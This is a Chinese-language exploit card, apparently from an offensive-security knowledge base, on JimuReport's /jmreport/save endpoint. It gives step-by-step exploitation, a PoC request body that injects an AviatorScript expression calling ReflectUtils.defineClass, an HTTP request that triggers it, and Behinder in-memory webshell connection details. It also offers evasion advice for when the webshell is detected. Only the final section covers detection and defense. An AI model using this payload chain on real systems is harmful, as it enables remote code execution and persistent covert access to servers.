---
id: web-java-component-jimureport-save-aviator-defineclass-behinder-memshell
title: JimuReport /jmreport/save 单元格 AviatorScript 注入 + ReflectUtils.defineClass 注册冰蝎内存马：/jmreport/show 触发求值、/jmreport/showme 以 Referer 鉴权连接
type: scenario
domain: web
path: web/java/component
technique: jimureport-save-aviator-defineclass-behinder-memshell
tags:
- java
- jimureport
- jeecgboot
- aviator
- defineclass
- memshell
- behinder
- expression-injection
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1049
  verified_at: '2026-12-10T19:05:56+08:00'
  notes: 已对照原文全文与34张图核对：图22-24 jeecgExploit检测及/jmreport/save请求体text=use+ReflectUtils.defineClass(KeyUtils,Hex.decodeHex)与响应success一致；图25 /jmreport/show触发；图26 冰蝎4.1以showme+password+Referer:Fvjxgwzbm连接并whoami得win-85b7f32vc8h administrator，与卡一致；内存马注册细节原文未展开已在卡内声明confidence medium；affected_versions原文未标注未设置
url: /docs/web/java/component/web-java-component-jimureport-save-aviator-defineclass-behinder-memshell/
draft: false
kb_aliases:
- 积木报表 save 注入内存马
- jmreport save defineClass 冰蝎
- /jmreport/showme 冰蝎内存马
- KeyUtils 内存马
- jeecgExploit AviatorScript 注入
- JimuReport Aviator 内存马
---

## 一句话结论

JimuReport 的 `/jmreport/save` 会把报表单元格 `text` 中以 `=` 开头的字符串交给 AviatorScript 求值；攻击者用 `use org.springframework.cglib.core.*` + `ReflectUtils.defineClass("...KeyUtils", Hex.decodeHex("<cafebabe 字节码>"), ClassLoader.getSystemClassLoader())` 把恶意类定义进 JVM，随后请求 `/jmreport/show` 渲染该报表触发执行，恶意类在内存中注册以 Referer 头为额外校验的请求处理端点 `/jmreport/showme`，冰蝎 4 以密码 + `Referer: <密钥>` 连接该 URL 即获得常驻内存的 JSP 型 WebShell（原文实测 whoami 得 administrator）。

## 原理

- **入口**：报表设计器把单元格内容以 JSON 提交到 `POST /jmreport/save`，单元格文本位于 `rows.<行>.cells.<列>.text`；保存/渲染链路对 `=` 开头的文本按 AviatorScript 表达式编译执行，`/jmreport/show` 按报表 id 渲染时会再次求值（本例以 show 请求触发执行，save 返回 success:true 仅表示保存成功）。
- **defineClass 加载字节码**：AviatorScript 的 `use` 语法可导入任意类；`org.springframework.cglib.core.ReflectUtils.defineClass(name, byte[], ClassLoader)` 把字节数组定义为新类。JeecgBoot 自带 spring-core/cglib 与 commons-codec，payload 用 `Hex.decodeHex("cafebabe...")` 解码十六进制类文件，再交给 defineClass 加载，类名伪装为 `org.apache.logging.l.KeyUtils`。
- **内存马注册与触发**：恶意类在加载/初始化过程中把自身注册进 Spring MVC/过滤器链（或替换请求映射），使 `/jmreport/showme` 成为冰蝎协议入口；由于它只存在于 JVM 内存、磁盘上无文件，规避了落地文件查杀，原文在写入后另做免杀处理以对抗杀软。
- **Referer 鉴权**：冰蝎连接配置要求 `Referer: Fvjxgwzbm`，恶意类把该头作为连接密钥，其他来源（含普通扫描器）访问 `/jmreport/showme` 不会进入 webshell 逻辑，降低被检测面。
- **为什么成立**：JimuReport 对单元格表达式缺少危险类/方法白名单，Aviator 的 `use` + `ReflectUtils` 直接打通类加载；类加载后注册的 handler 随应用常驻，后续请求不再依赖 save/show 注入点。

## 触发条件

- 目标暴露 JimuReport/JeecgBoot 报表模块的 `/jmreport/save` 与 `/jmreport/show`（本例端口 8085，token 参数为占位、X-Tenant-Id/JmReport-Tenant-Id 可为 null）。
- 服务端对单元格 `text` 做 AviatorScript 求值，且未禁用 `use`/静态方法调用/`ReflectUtils.defineClass`（取决于 JimuReport 版本与安全配置）。
- classpath 存在 spring-cglib 与 commons-codec（JeecgBoot 默认满足）。
- 攻击者能提供可用字节码；本例类职责是把自身注册为带 Referer 校验的冰蝎 handler，字节码内容原文未展开。

## 利用步骤

1. 用 jeecgExploit 等工具按“jeecg-boot-v2 AviatorScript 表达式注入”检测 `/jmreport/save`/`/jmreport/show` 可达性。
2. 构造最小报表 JSON：`designerObj={"id":"123456789","name":"erhuo","type":"datainfo"}`，`rows.0.cells.0.text` 填入 `=(use org.springframework.cglib.core.*;use org.apache.commons.codec.binary.*;ReflectUtils.defineClass("org.apache.logging.l.KeyUtils", Hex.decodeHex("<hex>"), ClassLoader.getSystemClassLoader()))`。
3. `POST /jmreport/save?previousPage=xxx&jmLink=<base64>&token=123123` 提交 JSON，响应 `success:true`，报表以 id 123456789 保存。
4. `POST /jmreport/show`，body `{"id":"123456789","apiUrl":"","params":"{\"pageNo\":1,...}"}`，渲染触发表达式，defineClass 加载并注册内存马。
5. 冰蝎 4 新建连接：URL `http://target:8085/jmreport/showme`，密码 `password`，自定义请求头 `Referer: Fvjxgwzbm`；连接成功后执行 `whoami`（原文得 `win-85b7f32vc8h\administrator`）。

## PoC

save 请求的关键 body（省略大量布局字段与 hex 字节码内容）：

```json
{"designerObj":{"id":"123456789","name":"erhuo","type":"datainfo"},
 "rows":{"0":{"cells":{"0":{"text":"=(use org.springframework.cglib.core.*;use org.apache.commons.codec.binary.*;ReflectUtils.defineClass(\"org.apache.logging.l.KeyUtils\", Hex.decodeHex(\"cafebabe...\"), ClassLoader.getSystemClassLoader()))"}}}},
 "name":"sheet1","freeze":"A1","styles":[],"cols":{"len":50},"validations":[],"dbexps":[],"dicts":[]}
```

触发：

```http
POST /jmreport/show?previousPage=xxx&jmLink=YWFhfHxiYmI=&token=123123 HTTP/1.1
Content-Type: application/json;charset=UTF-8

{"id":"123456789","apiUrl":"","params":"{\"pageNo\":1,\"pageSize\":10,\"jmViewFirstLoad\":\"1\"}"}
```

冰蝎连接：`/jmreport/showme` + 密码 + `Referer` 头。

## 变体与关联

- 同一 `/jmreport/save` 单元格注入的通用 RCE 形态见 [[web-java-component-jimureport-save-cell-expression-injection-rce]]（本卡是其 defineClass 内存马 + 冰蝎落地的完整实测变体）；其他入口如 `/jmreport/queryFieldBySql` 的 FreeMarker/Aviator 链见 [[web-java-component-jimureport-freemarker-jeecg-compute-aviator-rce]]。
- 内存马类如何注册 handler（Filter/HandlerMapping）未在原文展开，字节码以十六进制内嵌在请求中；不同版本/容器需调整注册方式，故 confidence 记为 medium。
- 若目标启用 Aviator 白名单禁用 `use`/静态方法，可换 FreeMarker `?new()` 或其它表达式链；若 `/jmreport/showme` 被扫出，可更换路径与 Referer 密钥重编译类。
- 冰蝎流量与内存马检测参见 [[defense-forensics-behinder-php-webshell-traffic-decrypt]] 等同族卡（JSP 型协议类似）。

## 检测与防御

- 升级 JimuReport/JeecgBoot 至修复版本；对报表单元格表达式禁用 `use`、静态方法调用与类加载，或整体关闭服务端表达式求值。
- WAF/审计特征：请求体出现 `=(use `、`ReflectUtils.defineClass`、`Hex.decodeHex`、`cafebabe`、`ClassLoader.getSystemClassLoader`；`/jmreport/showme` 等非官方路径与固定 Referer 密钥的异常访问。
- JVM 侧检测动态 defineClass 与运行时注册的 Filter/Handler；对报表服务启用 RASP 或类加载审计；限制应用出网与命令执行。
